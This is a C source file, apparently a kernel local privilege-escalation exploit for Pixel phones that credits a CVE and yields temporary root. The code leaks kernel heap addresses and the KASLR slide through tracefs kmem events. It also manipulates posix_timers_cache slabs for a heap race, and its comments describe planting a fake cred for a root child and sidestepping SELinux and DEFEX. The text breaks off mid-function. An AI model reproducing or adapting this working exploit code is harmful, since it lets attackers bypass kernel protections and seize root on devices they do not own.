/* Adapted from yoro1836/SamTimer ae73308f0f1be1436e9272c3cdb1e05585d62f73.
 * Upstream credits woshigenm/CVE-2026-98260 (MIT) and the aurora port.
 * Pixel-specific profile, entry points and worker are in offsets.h/pixel_main.inc.
 * Temporary runtime root only. Failed races may require a reboot.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <grp.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/ipc.h>
#include <sys/msg.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define SOCKBUF 8192

/* All kernel-build-specific constants (sites, cache sizes, struct offsets,
 * link-time symbols) live in the profile headers; only exploit tuning stays
 * here. Each device build compiles one payload with its own header. */
#if defined(PIXEL_PROFILE_PIXEL9)
#include "offsets_pixel9.h"
#elif defined(PIXEL_PROFILE_STALLION)
#include "offsets_stallion.h"
#elif defined(PIXEL_PROFILE_PIXEL10)
#include "offsets_pixel10.h"
#elif defined(PIXEL_PROFILE_PIXEL11)
#include "offsets_pixel11.h"
#else
#include "offsets.h"
#endif

/*
 * Base calibration needs the traced timer batch to grow posix_timers_cache,
 * i.e. to allocate new slab pages whose pfns are emitted by mm_page_alloc.
 * A cache that still has enough free objects (for example from earlier probe
 * runs or partial slabs cached on other CPUs) serves the whole traced batch
 * from existing slabs and emits no page_alloc record at all.  Profiles with
 * TIMER_SLAB_PRIMER first fill the free objects without tracing, so the
 * traced batch is forced to allocate fresh slabs.  TIMER_CAL_TRACED is the
 * number of timers created while tracing.
 */
#ifndef TIMER_SLAB_PRIMER
#define TIMER_SLAB_PRIMER 0
#endif
#ifndef TIMER_CAL_TRACED
#define TIMER_CAL_TRACED 512
#endif

/* (selinux_state / panic_on_warn / workqueue-UMH constants: offsets.h) */
/* (umh struct layouts + ROOT_UMH_* page slots: offsets.h) */
/* (DEFEX creds_hash, cred/task field offsets, init_* symbols: offsets.h) */

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_slide_set;
static int g_held;
/*
 * True while the root child runs with task->cred pointing into the fake
 * pool page: that page must not be freed (park_forever skips the drain).
 */
static int g_cred_live;
static int g_fake_stage;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;
static int g_main_tid;
static _Atomic int g_pipe_sprayed;
/*
 * Slab geometry of posix_timers_cache, learned by calibrate_base() on the
 * profiles that use the primer path (Pixel 10/11 are order-0 on 6.12).
 * The legacy path keeps the historical order-1 defaults.
 */
static unsigned g_slab_order = 1;
static unsigned long long g_slab_size = 0x2000ULL;
static unsigned long long g_slab_mask = 0x1fffULL;
static int g_slab_calibrated;

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    /* [+ms] elapsed-since-first-log prefix: makes the per-stage cost
     * (leak, each plant, each repair, late-load) visible in the log so
     * the slow spots can be measured instead of guessed. */
    static struct timespec t0;
    struct timespec now;
    va_list ap;

    clock_gettime(CLOCK_MONOTONIC, &now);
    if (!t0.tv_sec)
        t0 = now;
    long long ms = (long long)(now.tv_sec - t0.tv_sec) * 1000LL +
                   (long long)(now.tv_nsec - t0.tv_nsec) / 1000000LL;
    printf("[+%5lld.%03llds] ", ms / 1000LL, ms % 1000LL);

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static int g_cpus[TRACE_CPUS] = {0};
static int g_ncpus = 1;

static void init_cpus(void)
{
    cpu_set_t mask;
    int n = 0;

    /*
     * Prefer the affinity mask this process is actually allowed to use:
     * Android cpusets can exclude cores that are still online in sysfs.
     */
    if (sched_getaffinity(0, sizeof(mask), &mask) == 0)
    {
        for (int c = 0; c < TRACE_CPUS; c++)
            if (CPU_ISSET(c, &mask))
                g_cpus[n++] = c;
    }
    if (!n)
    {
        FILE *f = fopen("/sys/devices/system/cpu/online", "r");
        char buf[256];

        if (f)
    {
        if (fgets(buf, sizeof(buf), f))
            {
                char *p = buf;

                while (*p && n < TRACE_CPUS)
                {
                    char *end;
                    long a = strtol(p, &end, 10);
                    long b = a;

                    if (end == p)
                        break;
                    p = end;
                    if (*p == '-')
                    {
                        b = strtol(p + 1, &end, 10);
                        p = end;
                    }
                    if (b < a)
                        b = a;
                    for (long c = a; c <= b && n < TRACE_CPUS; c++)
                        if (c >= 0 && c < TRACE_CPUS)
                            g_cpus[n++] = (int)c;
                    if (*p == ',')
                        p++;
                    else
                        break;
                }
            }
            fclose(f);
        }
    }
    if (!n)
    {
        long nc = sysconf(_SC_NPROCESSORS_CONF);

        if (nc < 1)
            nc = 1;
        if (nc > TRACE_CPUS)
            nc = TRACE_CPUS;
        for (int i = 0; i < nc; i++)
            g_cpus[i] = i;
        n = (int)nc;
    }
    g_ncpus = n;
}

static int cpu_at(int idx)
{
    if (g_ncpus < 1)
        return 0;
    idx %= g_ncpus;
    if (idx < 0)
        idx += g_ncpus;
    return g_cpus[idx];
}

static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set)) {
        /* CPU may have been offlined after init_cpus(): keep the current
         * all-online affinity instead of killing the payload. */
        if (errno == EINVAL || errno == ESRCH)
            return;
        perror("sched_setaffinity");
        _exit(2);
    }
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    /*
     * The per-cpu trace buffer defaults to a few kB and the kmem events
     * flood it in milliseconds on a busy system, which starves every scan
     * (discover_page_types sees partial alloc/free pairs).  Grow it first
     * so the payload is self-contained instead of relying on the app to
     * have done it.
     */
    wr(TR "/buffer_size_kb", "8192\n");
    /*
     * Event triggers persist in tracefs across runs (and even reboots of
     * the tracing state), and re-registering a trigger that already exists
     * fails with EEXIST.  A leftover "disable_event:kmem:kmalloc" from an
     * earlier run keeps firing on rss_stat and silently turns the pipe
     * leak blind, so remove every form first (ignore failures), then
     * register the enables.  The bare syntax is correct; the ":unlimited"
     * suffix is just how tracefs displays the parsed trigger count.
     */
    static const char *evs[] = {
        "!disable_event:kmem:kmalloc\n",
        "!disable_event:kmem:kmem_cache_alloc\n",
        "!disable_event:kmem:kmem_cache_alloc_node\n",
        "!disable_event:kmem:mm_page_free\n",
        "!disable_event:kmem:mm_page_alloc\n",
        "!enable_event:kmem:kmem_cache_alloc\n",
        "!enable_event:kmem:kmem_cache_alloc_node\n",
        "!enable_event:kmem:mm_page_free\n",
        "!enable_event:kmem:mm_page_alloc\n",
        "!enable_event:kmem:kmalloc\n",
        "enable_event:kmem:kmem_cache_alloc\n",
        /* dup_task_struct() allocates via kmem_cache_alloc_node; without
         * this event the child task_struct address is never traced. */
        "enable_event:kmem:kmem_cache_alloc_node\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/* Pixel (VA_BITS=39) KASLR slide must land in [2^36, 3*2^36) on a 2MB
 * boundary; anything else is a mis-scan or a different build. */
static int slide_in_range(unsigned long long slide)
{
    return slide >= KASLR_MIN_SLIDE && slide < KASLR_MAX_SLIDE &&
           !(slide & KASLR_SLIDE_ALIGN);
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs_filtered(const unsigned char *b, size_t n,
                                      int pid, unsigned long long *out,
                                      int max, unsigned long long *first_site,
                                      size_t after)
{
    /*
     * Identify the k_itimer allocation site dynamically.  The KASLR slide on
     * this kernel has sub-2MB granularity, so the low 21 bits of the call
     * site are not constant across boots and must not be compared against a
     * hard-coded value.  Instead, the target allocations (CLOCK_*_CPUTIME
     * timer_create) all come from a single call site (do_timer_create), so
     * the dominant site among this pid's TIMER_ALLOC kernel allocations is
     * that call site.
     */
    unsigned long long cand_site[8];
    int cand_cnt[8];
    int nc = 0;

    for (int k = 0; k < 8; k++)
        cand_site[k] = 0, cand_cnt[k] = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;
        int f = 0;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != TIMER_ALLOC ||
            u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        for (int k = 0; k < nc; k++)
            if (cand_site[k] == site)
            {
                cand_cnt[k]++;
                f = 1;
                break;
            }
        if (!f && nc < 8)
        {
            cand_site[nc] = site;
            cand_cnt[nc] = 1;
            nc++;
        }
    }
    if (!nc)
        return 0;
    {
        int best = 0;

        for (int k = 1; k < nc; k++)
            if (cand_cnt[k] > cand_cnt[best])
                best = k;
        unsigned long long dom = cand_site[best];
        int cnt = 0;

        for (size_t i = 8; i + 32 <= n; i += 4)
        {
            unsigned long long site, ptr;

            if (u32(b, i - 4) != (unsigned)pid)
                continue;
            site = u64(b, i);
            if (site != dom)
                continue;
            ptr = u64(b, i + 8);
            if (i <= after)
                continue;
            if (u64(b, i + 16) != TIMER_ALLOC ||
                u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
                continue;
            if (!cnt && first_site)
                *first_site = site;
            if (cnt < max)
                out[cnt++] = ptr;
        }
        return cnt;
    }
}

static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    return scan_timer_allocs_filtered(b, n, pid, out, max, first_site, 0);
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 8) != CRED_REQ ||
            u64(b, i + 16) != CRED_ALLOC)
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        logf("  [credscan] cred=%#llx site_low=%#llx (n=%d)\n", ptr,
             site & 0x1fffff, found);
        /*
         * Keep the FIRST allocation: it is prepare_exec_creds(), the cred
         * that commit_creds() installs as the child's live cred.  Later
         * same-size allocs from the child are transient (alloc/free churn,
         * e.g. do_faccessat's prepare_creds/override_creds/revert_creds)
         * and are already freed when the write fires.
         */
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out,
                            unsigned long long *site_out,
                            unsigned long long expect_site)
{
    int found = 0;
    unsigned long long last_site = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        /*
         * The KASLR slide on this kernel has 2MB granularity, so a
         * hard-coded low-21-bit filter never matches.  Match the exact
         * runtime call site instead: dup_task_struct's
         * kmem_cache_alloc_node return address plus this boot's slide.
         */
        if (expect_site && site != expect_site)
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        /* task_struct_cachep object_size is the profile's TASK_ALLOC_BYTES
         * (bytes_req; bytes_alloc is only the same when already aligned). */
        if (req != TASK_ALLOC_BYTES && alloc != TASK_ALLOC_BYTES)
            continue;
        *out = ptr;
        last_site = site;
        found++;
    }
    if (site_out)
        *site_out = last_site;
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 8; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn ||
            (int)u32(b, i + 8) != (int)g_slab_order)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048] = {0};
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < TRACE_CPUS; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID
 * page_alloc pfns at the cache's slab order.  Partial-slab pairings are
 * noise; the true base wins by roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~g_slab_mask;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) ||
            (int)u32(b, i + 8) != (int)g_slab_order ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

#if TIMER_SLAB_PRIMER > 0
static int cmp_u64(const void *a, const void *b)
{
    unsigned long long x = *(const unsigned long long *)a;
    unsigned long long y = *(const unsigned long long *)b;

    return (x > y) - (x < y);
}

/* Hard caps for the calibration scratch arrays (indices must keep c <= 1024). */
#define CAL_TRACED_MAX 1024
#define CAL_PFN_MAX 128
#define CAL_PAIRS_MAX (CAL_TRACED_MAX * CAL_PFN_MAX)

static unsigned long long calibrate_base(unsigned char *raw)
{
    static unsigned long long ptrs[CAL_TRACED_MAX];
    static unsigned long long slabs[CAL_TRACED_MAX];
    static unsigned long long pfns[CAL_PFN_MAX];
    static unsigned long long cand[CAL_PAIRS_MAX];
    unsigned long long timer_site = 0;
    int primed = 0, made = 0, me = getpid();
    int c = 0, ns = 0, np = 0;
    long n, nc = 0;

#if TIMER_CAL_TRACED > CAL_TRACED_MAX
#error "TIMER_CAL_TRACED exceeds CAL_TRACED_MAX"
#endif
    /*
     * Exhaust any free posix_timers_cache objects before tracing.  These
     * timers stay allocated for the lifetime of the payload, keeping the
     * cache's existing slabs full so the traced batch below has to grow the
     * cache and emit order-1 mm_page_alloc records (pid = us).
     */
    if (TIMER_SLAB_PRIMER > 0)
    {
        struct sigevent pev;

        memset(&pev, 0, sizeof(pev));
        pev.sigev_notify = SIGEV_NONE;
        for (int i = 0; i < TIMER_SLAB_PRIMER; i++)
        {
            timer_t t;

            if (timer_create(CLOCK_MONOTONIC, &pev, &t))
                break;
            primed++;
        }
    }

    trace_start();
    for (int i = 0; i < TIMER_CAL_TRACED; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        unsigned order_cnt[8] = {0};
        size_t first_off[8], first_alloc_off = (size_t)-1;
        int best_order = -1, best_ord_cnt = 0;
        unsigned long long mask;
        unsigned long long best = 0, bestc = 0;

        for (int o = 0; o < 8; o++)
            first_off[o] = (size_t)-1;
        /*
         * Detect the timer cache's slab order from the page_alloc records
         * emitted for our pid while creating the traced batch.  Do not
         * hard-code order 1: some kernels/configs choose another order and
         * then a hard-coded order filter produces zero pfns.  Also remember
         * where the first such record sits in the buffer so timer pointers
         * from pre-existing slabs (before the first new slab allocation)
         * can be discarded.
         */
        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);
            unsigned order;

            if (pfn >= (1ULL << 26) ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            order = u32(raw, i + 8);
            if (order < 8)
            {
                order_cnt[order]++;
                if (first_off[order] == (size_t)-1)
                    first_off[order] = i;
            }
        }
        for (int o = 0; o < 8; o++)
            if ((int)order_cnt[o] > best_ord_cnt)
            {
                best_ord_cnt = (int)order_cnt[o];
                best_order = o;
            }
        if (best_order >= 0)
            first_alloc_off = first_off[best_order];
        c = scan_timer_allocs_filtered(raw, (size_t)n, me, ptrs,
                                       TIMER_CAL_TRACED, &timer_site,
                                       first_alloc_off);
        logf("[base-diag] primed=%d made=%d timer_allocs(c)=%d "
             "order_pfns(o0=%u,o1=%u,o2=%u,o3=%u) page_alloc_id=%u\n",
             primed, made, c, order_cnt[0], order_cnt[1], order_cnt[2],
             order_cnt[3], g_t_page_alloc);
        if (best_order < 0 || best_ord_cnt < 4 || c <= 0)
            return 0;

        /* Collect unique pfns for the cache's slab order. */
        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);
            int dup = 0;

            if (np >= CAL_PFN_MAX || pfn >= (1ULL << 26) ||
                u32(raw, i + 8) != (unsigned)best_order ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            for (int j = 0; j < np; j++)
                if (pfns[j] == pfn)
                {
                    dup = 1;
                    break;
                }
            if (!dup)
                pfns[np++] = pfn;
        }
        mask = ((unsigned long long)PAGE << best_order) - 1;
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~mask;
            int dup = 0;

            for (int j = 0; j < ns; j++)
                if (slabs[j] == slab)
                {
                    dup = 1;
                    break;
                }
            if (!dup)
                slabs[ns++] = slab;
        }
        /*
         * Pair every distinct timer slab with every page pfn of the same
         * order.  Only timer allocations after the first traced slab
         * page_alloc are kept, so the virtual slab set is exactly the
         * translation of the pfn set by the linear-map base.  The correct
         * translation matches every slab; any other offset matches at most
         * ns-1, so the peak is unique.
         */
        for (int i = 0; i < ns; i++)
            for (int j = 0; j < np && nc < CAL_PAIRS_MAX; j++)
                cand[nc++] = slabs[i] - (pfns[j] << 12);
        if (nc <= 0)
            return 0;
        qsort(cand, (size_t)nc, sizeof(cand[0]), cmp_u64);
        int max_hits = 0;
        for (long i = 0; i < nc;)
        {
            long j = i + 1;

            while (j < nc && cand[j] == cand[i])
                j++;
            if ((unsigned long long)(j - i) > bestc)
            {
                bestc = (unsigned long long)(j - i);
                best = cand[i];
                max_hits = 1;
            }
            else if ((unsigned long long)(j - i) == bestc)
                max_hits++;
            i = j;
        }
        logf("[base] made=%d best=%#llx count=%llu slabs=%d pfns=%d "
             "slab_order=%d\n",
             made, best, bestc, ns, np, best_order);
        logf("[profile] observed timer site=%#llx expected=%#llx delta=%#llx\n",
             timer_site, STATIC_TIMER_SITE, timer_site - STATIC_TIMER_SITE);
        if (timer_site < STATIC_TIMER_SITE)
            return 0;
        g_slide = timer_site - STATIC_TIMER_SITE;
        if (!slide_in_range(g_slide))
        {
            logf("[profile] timer slide=%#llx outside KASLR range [%#llx,%#llx)\n",
                 g_slide, KASLR_MIN_SLIDE, KASLR_MAX_SLIDE);
            return 0;
        }
        logf("[profile] timer site=%#llx slide=%#llx (candidate)\n",
             timer_site, g_slide);
        if (best_order > 1)
        {
            logf("[-] posix_timers_cache slab order=%d unsupported\n",
                 best_order);
            return 0;
        }
        if (bestc < 2 || bestc + 1 < (unsigned long long)ns || max_hits != 1)
        {
            logf("[-] ambiguous base vote bestcount=%llu slabs=%d peaks=%d\n",
                 bestc, ns, max_hits);
            return 0;
        }
        g_slab_order = (unsigned)best_order;
        g_slab_size = (unsigned long long)PAGE << best_order;
        g_slab_mask = g_slab_size - 1;
        g_slab_calibrated = 1;
        logf("[base] slab_size=%#llx slab_order=%u\n",
             g_slab_size, g_slab_order);
        return best;
    }
}
#else
static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64], timer_site = 0;
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &timer_site);

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        logf("[base-diag] made=%d timer_allocs(c)=%d order1_pfn(rn)=%d page_alloc_id=%u\n",
             made, c, rn, g_t_page_alloc);
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        logf("[profile] observed timer site=%#llx expected=%#llx delta=%#llx\n",
             timer_site, STATIC_TIMER_SITE, timer_site - STATIC_TIMER_SITE);
        if (timer_site < STATIC_TIMER_SITE)
            return 0;
        g_slide = timer_site - STATIC_TIMER_SITE;
        if (!slide_in_range(g_slide))
        {
            logf("[profile] timer slide=%#llx outside KASLR range [%#llx,%#llx)\n",
                 g_slide, KASLR_MIN_SLIDE, KASLR_MAX_SLIDE);
            return 0;
        }
        logf("[profile] timer site=%#llx slide=%#llx (candidate)\n",
             timer_site, g_slide);
        return bestc >= 4 ? best : 0;
    }
}
#endif

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

/*
 * Drain the posix_timers_cache SLUB partial list.  If the victim slab stays
 * on the partial list instead of returning to the buddy allocator, our
 * order-1 reclaim can never land on it.  Freeing every held timer and then
 * churning a large batch (alloc+free) empties the partial slabs so the next
 * freed victim slab goes back to the buddy, where the spray picks it up.
 */
static void drain_timers(void)
{
    struct sigevent ev;
    static timer_t tmp[4096];

    if (g_prefill)
    {
        for (int i = 0; i < PREFILL_TIMERS; i++)
